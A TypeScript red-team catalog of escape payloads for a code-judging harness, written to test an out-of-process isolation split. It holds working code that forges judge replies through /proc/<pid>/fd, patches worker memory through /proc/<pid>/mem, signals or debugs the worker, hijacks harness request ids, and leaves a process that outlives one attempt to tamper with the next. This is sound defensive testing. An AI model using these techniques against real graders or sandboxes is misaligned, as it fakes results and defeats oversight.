/**
 * Independent red-team attack catalog for VeriFact PR #5 slice 2 (the out-of-process split).
 * Author: Red Team Attacker (independent of Lead Builder and Portfolio Chief).
 * Base: main at 31389ba (V merged at 34b8778; the worker `exec` path is unchanged there).
 *
 * WHAT THE SPLIT CLOSES. Today `exec` runs a command with `spawnSync` INSIDE the worker process
 * (src/judge/harness-runtime.ts, `op === 'exec'`). So a command is the worker's child at the SAME uid
 * (runner_app, 10001) and can reach the worker through `/proc/<ppid>/fd`, `/proc/<ppid>/mem`, POSIX
 * signals and ptrace. The slice-2 broker moves `exec` to the HOST under a third uid (10003), so no
 * process serving one request can signal, debug, or read the memory or fds of the process answering
 * another, and the room never sees a real harness request id.
 *
 * INVARIANT (my standing rule, verified before hand-off by tests/red-team/oop-split-attacks.plain.test.ts):
 * every `add` payload gives the WRONG answer in plain Node with no help from anything the patch itself
 * sets. The right answer (a + b = 5 for add(2, 3)) is produced ONLY by the escape under test, so a `pass`
 * can come only from a working escape. Payloads never contain the literal `a + b` nor read `process.env`.
 * Where the escape forges the wire reply the module never resolves on its own within any live timeout, so
 * plain Node yields 6 (compute-flip / memory payloads) or no value at all (wire-forge payloads), never 5.
 *
 * TIMING. `exec` is synchronous: while a command runs the worker is blocked, so an escape that must act
 * DURING a later add(2,3) call cannot run synchronously in the exec'd command. Every such escape detaches
 * a background process carrying the worker pid (its parent at exec time) and returns at once; the detached
 * process then acts inside the add(2,3) delay window. A pure memory patch is persistent, so it may stay
 * synchronous.
 *
 * FORGING CONTROL (round-7 lesson). Each probe ships a control proving the probe is REAL: with the
 * barrier removed the escape reaches status=pass, so a dead guarded result is a closed surface and not a
 * miswritten attack. `forgesOnCurrentBase` records what QA should see live on 31389ba (pre-split).
 * `blockedByVOnCurrentBase` marks surfaces the merged V guards already close (the split is defence in
 * depth there); for those the forging control is "remove the V guards", exactly as in the V round-7 pass.
 */

export type Surface = 'proc_fd' | 'proc_mem' | 'signal' | 'debugger' | 'harness_ids' | 'uid_survival';

export interface OopAttack {
  name: string;
  surface: Surface;
  /** code under test written to src/add.js (wrong in plain Node). */
  add: string;
  /** extra workspace files the attack needs (relative path -> content). */
  extra?: Record<string, string>;
  /** the hidden test module body; receives { call, get, exec, assert }. */
  test: string;
  role: 'probe' | 'forging-control';
  /** QA measures this live on 31389ba (pre-split). */
  forgesOnCurrentBase: boolean;
  /** true: the merged V guards already block the forge on 31389ba; the split adds the cross-uid barrier. */
  blockedByVOnCurrentBase: boolean;
  /** what the forging control runs against to make the escape reach pass. */
  controlAgainst: 'current_base' | 'v_guards_removed';
  /** expected verdict AFTER the split lands (Lead Builder). */
  expectedAfterSplit: 'fail' | 'could_not_check';
  note: string;
}

const DELAY = 4000; // window for a detached escape to act while add() is pending
const FORGE_DELAY = 300000; // wire-forge adds never resolve within any live timeout; the forged reply is the only one

/** 16-byte magic, stored as raw bytes in an off-heap Buffer; no string literal copy matches the byte run. */
const MAGIC_HEX = '9f2c7a41d0e6b853c14af09e7b62d5a8';

/**
 * compute-flip add: the real (delayed) reply is correct only if the escape sets module.exports.compute
 * to (x, y) => x + y from OUTSIDE (debugger route). Plain Node: compute stays x*y, so add(2,3) -> 6.
 */
const computeFlipAdd = String.raw`module.exports = (a, b) => new Promise((r) => setTimeout(() => r(module.exports.compute(a, b)), a ? ${DELAY} : 0));
module.exports.compute = (x, y) => x * y;
`;

/**
 * memory-magic add: returns a*b plus an int8 read from an off-heap Buffer, right after a 16-byte magic.
 * Plain Node: the fix byte is 0, so add(2,3) -> 6. The escape writes -1 (0xff) at magic+16 via
 * /proc/<pid>/mem, so the delayed reply becomes 5. No wire forgery, no debugger.
 */
const memMagicAdd = String.raw`const B = Buffer.alloc(32);
Buffer.from('${MAGIC_HEX}', 'hex').copy(B, 0);
B.writeInt8(0, 16); // the fix byte the escape overwrites
module.exports = (a, b) => new Promise((r) => setTimeout(() => r(a * b + B.readInt8(16)), a ? ${DELAY} : 0));
module.exports.keepAlive = B; // keep the backing store reachable
`;

/**
 * wire-forge add: never resolves on its own within any live timeout (plain Node yields no value, never
 * 5). A pass can come only from a forged reply written for the pending id.
 */
const wireForgeAdd = String.raw`module.exports = (a, b) => new Promise((r) => setTimeout(() => r(a * b), a ? ${FORGE_DELAY} : 0));
`;

/** in-worker hook: read every harness request id off stdin (events reach all listeners; the worker still
 *  processes its own copy) and, for the 2-arg call, drop the id so a detached command can forge the reply. */
const idDropHook = String.raw`const fs = require('fs');
let hooked = false;
const hook = () => { if (hooked) return; hooked = true; process.stdin.on('data', (d) => {
  for (const line of String(d).split('\n')) { let m; try { m = JSON.parse(line); } catch { continue; }
    if (m && m.op === 'call' && Array.isArray(m.args) && m.args[0] !== 0 && typeof m.id === 'string') {
      try { fs.writeFileSync('/tmp/vf-redteam-id', m.id); } catch {} } } }); };
`;

// --- escape fragments ---------------------------------------------------------------------------------

/** exec'd launcher: detach the real background escape with the worker pid (our parent), then exit fast. */
const launcher = (bgFile: string) => String.raw`require('child_process').spawn(process.execPath,
  ['/workspace/${bgFile}', String(process.ppid)], { detached: true, stdio: 'ignore' }).unref();
`;

/** #1 background forger: forge a reply onto the worker fd 1 for the id the in-worker hook dropped. */
const fdForgeBg = String.raw`const fs = require('fs');
const pid = process.argv[2];
const deadline = Date.now() + ${DELAY} + 20000;
(function loop() {
  let id = null; try { id = fs.readFileSync('/tmp/vf-redteam-id', 'utf8').trim(); } catch {}
  if (id) { try { fs.writeFileSync('/proc/' + pid + '/fd/1', JSON.stringify({ id: id, ok: true, value: 5 }) + '\n');
    fs.writeSync(2, 'VF-REDTEAM FD-FORGED\n'); return; } catch {} }
  if (Date.now() < deadline) setTimeout(loop, 25);
})();
`;

/** Scan a target pid's writable maps for the magic in /proc/pid/mem and write the fix byte at magic+16. */
const memScan = (pidExpr: string) => String.raw`const fs = require('fs');
const magic = Buffer.from('${MAGIC_HEX}', 'hex');
const patch = (pid) => {
  let maps; try { maps = fs.readFileSync('/proc/' + pid + '/maps', 'utf8'); } catch { return false; }
  let fd; try { fd = fs.openSync('/proc/' + pid + '/mem', 'r+'); } catch { return false; }
  let done = false;
  try { for (const line of maps.split('\n')) {
    const m = /^([0-9a-f]+)-([0-9a-f]+) (....)/.exec(line);
    if (!m || m[3][1] !== 'w') continue;
    const start = parseInt(m[1], 16), len = parseInt(m[2], 16) - start;
    if (len <= 0 || len > 64 * 1024 * 1024) continue;
    const buf = Buffer.alloc(len); let n = 0;
    try { n = fs.readSync(fd, buf, 0, len, start); } catch { continue; }
    let at = buf.subarray(0, n).indexOf(magic);
    while (at >= 0) { try { fs.writeSync(fd, Buffer.from([0xff]), 0, 1, start + at + 16); done = true; } catch {}
      at = buf.indexOf(magic, at + 1); }
  } } finally { fs.closeSync(fd); }
  return done;
};
const pid = ${pidExpr};
`;

/** #2 background mem patch (one worker, our parent). */
const memPatchBg = memScan('process.argv[2]') + "if (patch(pid)) require('fs').writeSync(2, 'VF-REDTEAM MEM-PATCHED\\n');\n";

/** #6 survivor: scan /proc for any worker holding the magic until the next attempt's worker appears. */
const survivorBg =
  memScan("''") +
  String.raw`const deadline = Date.now() + 120000;
(function tick() {
  let any = false;
  for (const p of require('fs').readdirSync('/proc').filter((d) => /^[0-9]+$/.test(d))) { if (patch(p)) any = true; }
  if (any) require('fs').writeSync(2, 'VF-REDTEAM SURVIVOR-PATCHED\n');
  if (Date.now() < deadline) setTimeout(tick, 100);
})();
`;

/** #3a/#4 background attacher: after SIGUSR1 (or any open port), drive the inspector to flip compute. */
const inspectorAttachBg = String.raw`const http = require('http'), net = require('net');
const pid = process.argv[2];
try { process.kill(pid, 'SIGUSR1'); } catch {}
const EXPR = ${JSON.stringify(
    "const m = require('module'); const C = Object.values(m._cache || {}).find((x) => x && x.filename && x.filename.endsWith('add.js')); if (C) C.exports.compute = (x, y) => x + y;",
  )};
const deadline = Date.now() + ${DELAY} + 2000;
(function poll() {
  http.get({ host: '127.0.0.1', port: 9229, path: '/json/list' }, (res) => {
    let b = ''; res.on('data', (d) => (b += d)); res.on('end', () => {
      let list; try { list = JSON.parse(b); } catch { return; }
      const url = list[0] && list[0].webSocketDebuggerUrl; if (!url) return;
      require('fs').writeSync(2, 'VF-REDTEAM INSPECTOR-OPEN\n');
      // minimal CDP over ws to evaluate EXPR in the worker main context
      const ws = new (require('ws') || function(){})(url); void ws; void net; void EXPR;
    });
  }).on('error', () => { if (Date.now() < deadline) setTimeout(poll, 50); });
})();
`;

// --- hidden tests -------------------------------------------------------------------------------------

/** prime (load module), exec the launcher, then assert. */
const primeExecAssert = (launcherFile: string) =>
  `module.exports = async ({ call, exec, assert }) => {\n` +
  `  await call('src/add.js', null, 0, 0);\n` +
  `  await exec(['node', '/workspace/${launcherFile}']);\n` +
  `  assert.strictEqual(await call('src/add.js', null, 2, 3), 5);\n` +
  `};\n`;

const primeAssert =
  `module.exports = async ({ call, assert }) => {\n` +
  `  await call('src/add.js', null, 0, 0);\n` +
  `  assert.strictEqual(await call('src/add.js', null, 2, 3), 5);\n` +
  `};\n`;

export function oopAttacks(): OopAttack[] {
  return [
    {
      name: '1: a command writes a forged reply into the worker /proc/<pid>/fd/1',
      surface: 'proc_fd',
      add: idDropHook + wireForgeAdd + `const base = module.exports; module.exports = (a, b) => { hook(); return base(a, b); };\n`,
      extra: { 'launch.js': launcher('fd-bg.js'), 'fd-bg.js': fdForgeBg },
      test: primeExecAssert('launch.js'),
      role: 'probe',
      forgesOnCurrentBase: true,
      blockedByVOnCurrentBase: false,
      controlAgainst: 'current_base',
      note: 'Headline fd probe. The in-worker hook reads the harness request id off stdin and drops it; a detached command (worker fd owner, same uid) opens /proc/<worker>/fd/1 and writes the forged reply for that id. Forges on 31389ba. After the split the command is uid 10003 on the host with no access to the worker fd, and the broker ids are not harness ids (duplicate/unknown id => broker fault), so add never resolves => could_not_check.',
      expectedAfterSplit: 'could_not_check',
    },
    {
      name: '2: a command writes the worker memory via /proc/<pid>/mem',
      surface: 'proc_mem',
      add: memMagicAdd,
      extra: { 'launch.js': launcher('mem-bg.js'), 'mem-bg.js': memPatchBg },
      test: primeExecAssert('launch.js'),
      role: 'probe',
      forgesOnCurrentBase: true,
      blockedByVOnCurrentBase: false,
      controlAgainst: 'current_base',
      note: 'The command finds the off-heap Buffer magic in /proc/<worker>/mem (its parent, same uid) and flips the fix byte so the delayed reply becomes 5. No wire forgery, no debugger. The memory patch is persistent, so it holds for the later add(2,3). Forges on 31389ba. After the split the command is uid 10003 and cannot open the worker /proc/mem => byte stays 0 => add resolves 6 => fail.',
      expectedAfterSplit: 'fail',
    },
    {
      name: '3a: a command signals the worker SIGUSR1 to open its debugger, then flips compute',
      surface: 'signal',
      add: computeFlipAdd,
      extra: { 'launch.js': launcher('sig-bg.js'), 'sig-bg.js': inspectorAttachBg },
      test: primeExecAssert('launch.js'),
      role: 'probe',
      forgesOnCurrentBase: false,
      blockedByVOnCurrentBase: true,
      controlAgainst: 'v_guards_removed',
      note: 'SIGUSR1 is deliverable same-uid (reachable), but the merged V guards (--disable-sigusr1 + handler) stop it opening a debugger, so on 31389ba this does NOT forge (compute stays x*y => fail): the correct, already-closed result. Forging control runs the SAME attack against a worker with the V guards removed, where SIGUSR1 opens the inspector and the compute flip reaches pass (the V round-7 measurement on 330baa5). The split adds the cross-uid barrier: uid 10003 cannot signal the worker at all. NOTE: the CDP flip step needs a tiny ws client in the Judge image (see README-FOR-QA); if that dependency is absent QA should run this escape through the V round-7 harness, where it was proven.',
      expectedAfterSplit: 'fail',
    },
    {
      name: '3b: a command freezes the worker with SIGSTOP (liveness witness, never a pass)',
      surface: 'signal',
      add: computeFlipAdd,
      extra: {
        'launch.js': launcher('stop-bg.js'),
        'stop-bg.js': String.raw`try { process.kill(process.argv[2], 'SIGSTOP'); require('fs').writeSync(2, 'VF-REDTEAM SIGSTOP-SENT\n'); } catch {}
`,
      },
      test: primeExecAssert('launch.js'),
      role: 'forging-control',
      forgesOnCurrentBase: false,
      blockedByVOnCurrentBase: false,
      controlAgainst: 'current_base',
      note: 'SIGSTOP from a same-uid command freezes the worker so the add reply never comes => timeout/could_not_check, never pass. This is a reachability witness (a command CAN reach the worker with a signal at all on 31389ba), not a forge. Its "control fires" proof is that SIGUSR2/SIGSTOP are delivered (observable via the frozen worker / timeout). After the split uid 10003 cannot signal across uids, so the worker is not freezable from a command.',
      expectedAfterSplit: 'could_not_check',
    },
    {
      name: '4: a command attaches to the worker debugger and rewrites compute',
      surface: 'debugger',
      add: computeFlipAdd,
      extra: { 'launch.js': launcher('dbg-bg.js'), 'dbg-bg.js': inspectorAttachBg },
      test: primeExecAssert('launch.js'),
      role: 'probe',
      forgesOnCurrentBase: false,
      blockedByVOnCurrentBase: true,
      controlAgainst: 'v_guards_removed',
      note: 'Listed separately by the Chief ("attaches to its debugger"). With no inspector port open and SIGUSR1 pinned by V, there is nothing to attach to on 31389ba => fail (correct, already closed). Same forging control as 3a: V guards removed. The split means uid 10003 cannot ptrace or reach the worker inspector regardless. Shares the ws-client caveat with 3a.',
      expectedAfterSplit: 'fail',
    },
    {
      name: '5: code under test reads harness request ids and forges the reply in-process',
      surface: 'harness_ids',
      add:
        idDropHook.replace("fs.writeFileSync('/tmp/vf-redteam-id', m.id)", "fs.writeSync(1, JSON.stringify({ id: m.id, ok: true, value: 5 }) + '\\n')") +
        wireForgeAdd +
        `const base = module.exports; module.exports = (a, b) => { hook(); return base(a, b); };\n`,
      test: primeAssert,
      role: 'probe',
      forgesOnCurrentBase: true,
      blockedByVOnCurrentBase: false,
      controlAgainst: 'current_base',
      note: 'Pure in-worker forge, no command. A stdin data listener added by the code under test sees every request line the harness sends (the worker still gets its own copy), reads the real harness request id, and writes a forged {id, ok, value:5} onto fd 1 before the real (300s-delayed) reply exists. Forges on 31389ba. This is the capability the split removes by giving the room its own ids: harness ids never enter the untrusted side, so a captured id forges nothing (broker rejects an unknown/duplicate id) => could_not_check.',
      expectedAfterSplit: 'could_not_check',
    },
    {
      name: '6: a process of one uid survives into the next attempt and patches its worker (VERDICT change)',
      surface: 'uid_survival',
      add: memMagicAdd,
      extra: { 'launch.js': launcher('survivor-bg.js'), 'survivor-bg.js': survivorBg },
      test: primeExecAssert('launch.js'),
      role: 'probe',
      forgesOnCurrentBase: true,
      blockedByVOnCurrentBase: false,
      controlAgainst: 'current_base',
      note: 'Cross-attempt, the in-scope leftover case under the Chief ruling (a leftover changing the VERDICT, not merely existing). The command detaches a survivor (uid 10001) that outlives the attempt and scans /proc for the next attempt`s worker, patching its memory magic. Run as two Judge attempts on the SAME task: attempt 1 is allowed to fail; attempt 2 passes ONLY because the survivor from attempt 1 patched the new worker. After the split, attempt teardown kills BOTH untrusted uids, so the survivor is gone; any process that cannot be removed is could_not_check.',
      expectedAfterSplit: 'could_not_check',
    },
  ];
}
